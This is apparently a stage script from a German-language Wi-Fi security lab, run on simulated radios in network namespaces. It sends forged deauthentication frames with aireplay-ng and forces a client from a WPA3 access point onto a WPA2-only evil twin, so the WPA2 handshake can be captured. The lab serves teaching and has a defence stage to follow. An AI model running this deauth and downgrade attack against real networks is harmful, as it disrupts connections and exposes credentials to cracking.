#!/usr/bin/env bash
# STAGE 4 — Downgrade (Akt 2, Teil 2): gefaelschte Deauths -> Client auf WPA2
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/lib.sh"
need_root

banner "STAGE 4 — Downgrade-Angriff: Deauth -> Roaming -> WPA2 (Evil Twin)"

TGT_BSSID=$(mac_in_ns "$NS_TGT" "$IF_TGT")
ROGUE_BSSID=$(mac_in_ns "$NS_ROGUE" "$IF_ROGUE")
CLI_MAC=$(mac_in_ns "$NS_CLI" "$IF_CLI")

echo "[*] Ziel-AP (WPA3/Transition): $TGT_BSSID  (Kanal $CH_TARGET)"
echo "[*] Rogue-AP (nur WPA2)     : $ROGUE_BSSID (Kanal $CH_ROGUE)"
echo "[*] Client                  : $CLI_MAC"
echo

# HINWEIS: Der Client haengt hier per SAE (WPA3), und der Ziel-AP erzwingt PMF
# fuer SAE (sae_require_mfp=1). Gegen diese AKTIVE SAE-Verbindung prallen die
# gefaelschten Deauths daher AB (802.11w) -> der Status bleibt COMPLETED.
# Wir senden sie trotzdem, weil (a) sie fuer die Auswertung als Deauth-Frames
# auf Kanal 1 im pcap landen und (b) der Kontrast "Deauth wirkungslos gegen SAE"
# genau der Lerneffekt ist. Das eigentliche Downgrade macht der Roam weiter unten.
echo "[*] Sende gefaelschte Deauth-Frames an den Client ..."
echo "    (Erwartung: prallt an der aktiven SAE-Verbindung ab -> PMF schuetzt)"
ip netns exec "$NS_ATK" aireplay-ng --deauth 10 \
    -a "$TGT_BSSID" -c "$CLI_MAC" \
    -D --ignore-negative-one "$IF_MON1" || true

sleep 2
echo "[*] Client-Status direkt nach Deauth (sollte noch SAE/COMPLETED sein):"
client_status
echo

# ----------------------------------------------------------------------------
# HINWEIS ZUR EHRLICHKEIT DER SIMULATION:
# Reines mac80211_hwsim modelliert KEINE Signalstaerke/Pfadverluste (beide APs
# erscheinen im Scan gleich "laut", z.B. -30 dBm). Deshalb waehlt der Client
# nach dem Deauth nicht automatisch "den staerkeren" Rogue-AP -- und ein reines
# 'wpa_cli roam' driftet unter derselben SSID zum sichereren SAE-BSSID zurueck.
# Wir erzwingen das Roaming daher deterministisch: Ziel-BSSID temporaer sperren
# (bssid_ignore) + Rogue-BSSID am Netzwerk pinnen (set_network bssid) + reassociate.
# So bleibt nur die WPA2-Tuer des Rogue -> wir zeigen das ERGEBNIS (WPA2-Assoziation
# + 4-Way-Handshake). Die signalstaerke-getriebene Variante ist Layer 2 (wmediumd,
# siehe README) -- dort wird dieser erzwungene Roam unnoetig.
# ----------------------------------------------------------------------------
NETID=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" list_networks 2>/dev/null \
        | awk 'NR>1 && $2=="'"$SSID"'"{print $1; exit}')
[[ -n "${NETID:-}" ]] || NETID=0
echo "[*] Verwende Netzwerk-ID $NETID fuer SSID '$SSID'."

echo "[*] Sperre Ziel-BSSID ($TGT_BSSID) und pinne Rogue-BSSID ($ROGUE_BSSID) ..."
# 'bssid_ignore' heisst in aelteren wpa_supplicant-Versionen 'blacklist'.
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" bssid_ignore "$TGT_BSSID" >/dev/null 2>&1 \
  || ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" blacklist "$TGT_BSSID" >/dev/null 2>&1 || true
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" bssid "$ROGUE_BSSID" >/dev/null 2>&1 || true

echo "[*] Erzwinge Neu-Assoziation zum Rogue-AP (WPA2) ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" reassociate >/dev/null 2>&1 || true

echo "[*] Warte auf (Wieder-)Assoziation am Rogue-BSSID ..."
for i in $(seq 1 15); do
  state=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^wpa_state=//p')
  cur=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
  [[ "$state" == "COMPLETED" && "${cur,,}" == "${ROGUE_BSSID,,}" ]] && break
  sleep 1
done

echo
echo "[+] Client-Status nach dem Angriff:"
client_status
echo
km=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^key_mgmt=//p')
bssid=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
# wpa_cli meldet je nach Version "WPA-PSK" ODER "WPA2-PSK" -> beide zaehlen als Erfolg.
if [[ "$km" == "WPA-PSK" || "$km" == "WPA2-PSK" ]] && [[ "${bssid,,}" == "${ROGUE_BSSID,,}" ]]; then
  echo "[+] DOWNGRADE VOLLZOGEN: key_mgmt=$km am Rogue-BSSID ($ROGUE_BSSID)."
  echo "    Vorher SAE (WPA3), jetzt WPA2-PSK -> der WPA2-4-Way-Handshake liegt in $CAP_CH6."
else
  echo "[i] key_mgmt=$km, bssid=$bssid — Downgrade nicht bestaetigt."
  echo "    Pruefe, ob der Rogue-AP laeuft (pgrep -a hostapd) und im Scan sichtbar ist,"
  echo "    oder nutze Layer-2 (wmediumd) fuer echtes Signal-Roaming."
fi
echo

# ----------------------------------------------------------------------------
# Aufraeumen: Ziel-BSSID wieder freigeben und den BSSID-Pin loesen, damit der
# naechste Stage (05_pmf_contrast.sh) mit normalem Baseline-Verhalten startet.
# ----------------------------------------------------------------------------
echo "[*] Loese BSSID-Pin und Ziel-BSSID-Sperre wieder (fuer sauberen Start von Stage 5) ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" bssid "00:00:00:00:00:00" >/dev/null 2>&1 || true
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" bssid_ignore clear >/dev/null 2>&1 \
  || ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" blacklist clear >/dev/null 2>&1 || true
echo

echo "    Weiter mit: sudo ./05_pmf_contrast.sh   (Verteidigungs-Kontrast)"
